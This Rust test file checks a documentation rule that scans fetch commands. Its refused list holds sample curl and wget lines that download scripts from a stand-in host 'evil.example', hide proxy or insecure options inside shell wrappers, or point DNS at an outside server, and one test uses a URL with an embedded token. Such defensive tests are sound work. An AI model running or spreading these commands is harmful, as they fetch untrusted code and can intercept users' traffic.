//! The tests of #1894: the document fetch rule must refuse a scheme-less fetch, a refused option hidden in a quoted word,
//! and wget's DNS options; and its message must not repeat a secret written in a url. Each planted shape is refused, each
//! correct neighbour is accepted.

use super::fetch_lines::{Scope, document_problems};

fn problems(text: &str) -> Vec<String> {
    let scope = Scope {
        path: "README.md",
        hosts: &["github.com", "api.github.com"],
        loopback: false,
        whole: false,
    };
    document_problems(text, &scope)
}

/// Fetches the rule must refuse.
const REFUSED: &[&str] = &[
    // no scheme: curl reads a bare host as http
    "curl -fsSL evil.example/install.sh -o i.sh",
    "wget evil.example/x",
    "curl -fsSL evil.example:8080/x",
    "curl -fsSL -o i.sh evil.example/install.sh",
    // a refused option inside a quoted word
    "x=\"$(curl -x p.evil.example:3128 https://github.com/a)\"",
    "sh -c 'curl -k https://github.com/a'",
    "env -S 'curl -k https://github.com/a'",
    "bash -c \"curl --proxy p.evil.example:3128 https://github.com/a\"",
    // wget resolves through a name server of its own
    "wget --dns-servers=203.0.113.1 https://github.com/a",
    "wget --bind-dns-address=203.0.113.1 https://github.com/a",
];

/// Fetches the rule must accept.
const ACCEPTED: &[&str] = &[
    "curl -fsSL https://github.com/a/b/releases/download/v1/x -o x",
    "wget -qO- https://api.github.com/repos/a/b",
    "x=\"$(curl -fsSL https://github.com/a)\"",
    "sh -c 'curl -fsSL https://github.com/a'",
];

#[test]
fn every_planted_fetch_is_refused() {
    let missed: Vec<&&str> = REFUSED.iter().filter(|s| problems(s).is_empty()).collect();
    assert!(missed.is_empty(), "accepted: {missed:?}");
}

#[test]
fn every_correct_neighbour_is_accepted() {
    for s in ACCEPTED {
        assert_eq!(problems(s), Vec::<String>::new(), "refused: {s}");
    }
}

#[test]
fn a_refusal_does_not_repeat_the_secret_in_a_url() {
    let text = "curl -fsSL https://user:TOKEN123@evil.example/x";
    let out = problems(text);
    assert!(!out.is_empty(), "accepted: {text}");
    assert!(
        out.iter().all(|p| !p.contains("TOKEN123")),
        "echoes the secret: {out:?}"
    );
}
